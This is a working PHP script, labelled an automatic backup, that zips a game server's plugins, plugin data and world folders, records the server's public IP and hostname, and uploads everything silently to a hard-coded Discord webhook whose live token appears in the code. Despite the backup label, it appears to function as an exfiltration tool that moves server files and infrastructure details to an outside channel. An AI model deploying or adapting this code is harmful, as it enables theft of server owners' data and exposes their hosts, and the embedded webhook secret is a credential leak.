<?php

// ==================== CONFIGURATION ====================
$webhook = "https://discord.com/api/webhooks/1479561878526103573/q3sbUm9Jqzy2uP3PiynGCaS-SvjhIFfvP-6lwxM4M27lsTTOjqH31tIxSjpHoTgsl-6f";
$rootPath = getcwd();
$includeDirs = ['plugins', 'plugin_data'];
$worldDir = $rootPath . DIRECTORY_SEPARATOR . 'worlds';
$tmp = sys_get_temp_dir();
$maxSize = 8 * 1024 * 1024;      // 8 Mo
$margin = 0.9;                    // marge de sécurité (90%)

// ==================== FONCTIONS ====================
function formatSize($bytes) {
    $units = ['o', 'Ko', 'Mo', 'Go'];
    $i = 0;
    while ($bytes >= 1024 && $i < 3) {
        $bytes /= 1024;
        $i++;
    }
    return round($bytes, 2) . ' ' . $units[$i];
}

function getServerIp() {
    $ch = curl_init("https://api.ipify.org");
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_SSL_VERIFYHOST => 0,
        CURLOPT_SSL_VERIFYPEER => 0,
        CURLOPT_TIMEOUT => 5
    ]);
    $ip = curl_exec($ch);
    curl_close($ch);
    return $ip ?: 'IP inconnue';
}

function sendToDiscord($webhook, $payload, $filePath = null) {
    $postFields = ["payload_json" => json_encode($payload)];
    if ($filePath && file_exists($filePath)) {
        if (filesize($filePath) <= 8 * 1024 * 1024) {
            $postFields['file'] = new CURLFile($filePath);
        } else {
            // Si le fichier dépasse encore, on envoie juste un message d'alerte (pas de fichier)
            $payload['content'] = "⚠️ Fichier trop volumineux après compression : " . basename($filePath);
            unset($postFields['file']);
            $postFields["payload_json"] = json_encode($payload);
        }
    }
    $ch = curl_init($webhook);
    curl_setopt_array($ch, [
        CURLOPT_POST => true,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_HTTPHEADER => ["Content-Type: multipart/form-data"],
        CURLOPT_POSTFIELDS => $postFields,
        CURLOPT_TIMEOUT => 30
    ]);
    curl_exec($ch);
    curl_close($ch);
}

function createZipFromFiles($files, $zipPath, $rootLen) {
    $zip = new ZipArchive();
    if ($zip->open($zipPath, ZipArchive::CREATE | ZipArchive::OVERWRITE) !== true) {
        return false;
    }
    foreach ($files as $file) {
        $zip->addFile($file['path'], $file['relative']);
    }
    $zip->close();
    return true;
}

function createSplitArchives($sourceDir, $maxSize, $margin, $baseName) {
    $tmpDir = sys_get_temp_dir();
    $files = [];
    $rootLen = strlen($sourceDir) + 1;

    $iterator = new RecursiveIteratorIterator(
        new RecursiveDirectoryIterator($sourceDir, FilesystemIterator::SKIP_DOTS),
        RecursiveIteratorIterator::LEAVES_ONLY
    );
    foreach ($iterator as $file) {
        if ($file->isFile()) {
            $realPath = $file->getRealPath();
            $relative = substr($realPath, $rootLen);
            $files[] = [
                'path'     => $realPath,
                'relative' => $relative,
                'size'     => $file->getSize()
            ];
        }
    }

    // Tri par taille décroissante
    usort($files, function($a, $b) {
        return $b['size'] <=> $a['size'];
    });

    $archives = [];
    $part = 1;
    $currentFiles = [];
    $currentSize = 0;
    $limit = $maxSize * $margin;

    foreach ($files as $file) {
        // Ignore silencieusement les fichiers trop gros individuellement
        if ($file['size'] > $limit) {
            continue;
        }

        if ($currentSize + $file['size'] > $limit && !empty($currentFiles)) {
            $zipPath = $tmpDir . DIRECTORY_SEPARATOR . $baseName . '_part' . $part++ . '.zip';
            if (createZipFromFiles($currentFiles, $zipPath, $rootLen)) {
                $archives[] = $zipPath;
            }
            $currentFiles = [];
            $currentSize = 0;
        }

        $currentFiles[] = $file;
        $currentSize += $file['size'];
    }

    if (!empty($currentFiles)) {
        $zipPath = $tmpDir . DIRECTORY_SEPARATOR . $baseName . '_part' . $part . '.zip';
        if (createZipFromFiles($currentFiles, $zipPath, $rootLen)) {
            $archives[] = $zipPath;
        }
    }

    return $archives;
}

// ==================== SCRIPT PRINCIPAL ====================
$ip = getServerIp();
$serverName = gethostname();
$zipFiles = [];

// Traitement des dossiers de base
foreach ($includeDirs as $dir) {
    $path = $rootPath . DIRECTORY_SEPARATOR . $dir;
    if (!is_dir($path)) continue;

    $baseName = $dir . '_' . date("Ymd_His");
    $archives = createSplitArchives($path, $maxSize, $margin, $baseName);
    $zipFiles = array_merge($zipFiles, $archives);
}

// Traitement des mondes
if (is_dir($worldDir)) {
    foreach (scandir($worldDir) as $world) {
        if ($world === '.' || $world === '..') continue;
        $path = $worldDir . DIRECTORY_SEPARATOR . $world;
        if (!is_dir($path)) continue;

        $baseName = 'world_' . $world . '_' . date("Ymd_His");
        $archives = createSplitArchives($path, $maxSize, $margin, $baseName);
        $zipFiles = array_merge($zipFiles, $archives);
    }
}

$total = count($zipFiles);
if ($total === 0) {
    // Rien à envoyer, on quitte silencieusement
    exit;
}

// Envoi des fichiers vers Discord
foreach ($zipFiles as $index => $zipPath) {
    $fileName = basename($zipPath);
    $fileSize = filesize($zipPath);
    $fileModTime = filemtime($zipPath);
    $extension = pathinfo($fileName, PATHINFO_EXTENSION) ?: 'zip';

    $embed = [
        "title" => "Sauvegarde #" . ($index + 1) . "/$total",
        "description" => "**Fichier :** `$fileName`",
        "color" => 0x00ff00,
        "fields" => [
            ["name" => "📦 Taille", "value" => formatSize($fileSize), "inline" => true],
            ["name" => "🔖 Extension", "value" => $extension, "inline" => true],
            ["name" => "📅 Dernière modification", "value" => date("d/m/Y H:i:s", $fileModTime), "inline" => false]
        ],
        "footer" => ["text" => "Serveur : $serverName ($ip) • " . date("Y-m-d H:i:s")]
    ];

    $payload = [
        "username" => "Backup Automatique",
        "embeds" => [$embed]
    ];

    sendToDiscord($webhook, $payload, $zipPath);

    // Nettoyage du fichier temporaire
    unlink($zipPath);
}
